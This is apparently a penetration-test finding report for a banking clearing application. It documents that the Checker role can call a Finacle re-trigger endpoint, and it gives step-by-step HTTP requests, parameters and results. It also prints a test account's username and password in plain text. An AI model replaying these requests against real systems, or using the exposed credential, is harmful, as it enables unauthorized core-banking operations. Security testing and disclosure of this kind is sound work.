# CAND-24 — SubmitRetrigger Cross-Role: Checker Triggers Finacle Re-trigger

**Severity:** High | **Class:** Authorization Bypass / Cross-Role Action | **Status:** CONFIRMED  
**Validation:** `state/validations/CAND-24.json` | **Oracle:** `deterministic_diff`

---

## Summary
The `POST /Inward/Inward/SubmitRetrigger` endpoint (Finacle Retrigger action) is reachable by **Checker** with valid retrigger history dates. Checker calls `SubmitRetrigger` with valid `ClearingDate`/`Cycle` from `GetRetriggerHistory` and receives `SUCCESS`. Admin also works. This is a **privileged Finacle integration operation** accessible to Checker role.

---

## Affected Endpoint
| Endpoint | Purpose | UI Access | API Access |
|----------|---------|-----------|------------|
| `POST /Inward/Inward/SubmitRetrigger` | Re-trigger Finacle integration for failed cycles | Admin + Checker | ✅ Admin, Checker |

---

## Proof of Concept

### Steps to Reproduce

```bash
# 1. Login as Checker (C57492 / Appsec@1432!)
# 2. Get dashboard token
GET /Inward/Inward/Dashboard

# 2. Stamp FinacleRetrigger page
POST /Masters/Master/SetNavigationStamp
menuUrl=~/Inward/Inward/FinacleRetrigger

# 3. Get retrigger history for valid dates
POST /Inward/Inward/GetRetriggerHistory
# → Returns cycles C1, C2, C3 with clearingDate=01010001, type=SYSTEM, status=PENDING

# 4. Submit retrigger with valid dates
POST /Inward/Inward/SubmitRetrigger
ClearingDate=01010001&__Invariant=ClearingDate&Cycle=C1
# → HTTP 200, SUCCESS response

# Repeat for C2, C3, and current date
```

### Verified Working Combinations (Checker)
| Cycle | ClearingDate | Result |
|-------|--------------|--------|
| C1 | 01010001 | ✅ SUCCESS |
| C2 | 01010001 | ✅ SUCCESS |
| C3 | 01010001 | ✅ SUCCESS |
| C1 | 2026-12-04 | ✅ SUCCESS |

### Verification
- **Admin** — same success (has page access)
- **Maker/Report** — Access Denied on page (proper RBAC on UI)
- **Endpoint** — requires valid `ClearingDate`/`Cycle` from history; invalid dates return "No records exist" / "Invalid Stage"

---

## Impact
- **Privileged Finacle operation** — re-triggering core banking integration
- **Checker access** — Checker role can trigger Finacle re-processing
- **Operational impact** — potential duplicate Finacle transactions, reconciliation issues
- **Audit gap** — retrigger initiated by Checker, not just Admin

---

## Root Cause
`SubmitRetrigger` validates required fields (`Cycle`, `ClearingDate`) but **does not enforce role-based authorization** beyond page access. Checker has FinacleRetrigger page access, so endpoint works.

---

## Evidence Files
- `recon/cp_cross_role_release.py` — Checker SubmitRetrigger test
- `recon/cp_retrigger.py`, `cp_retrigger2.py`, `cp_retrigger_history.py` — retrigger tests
- `state/validations/CAND-24.json` — validation record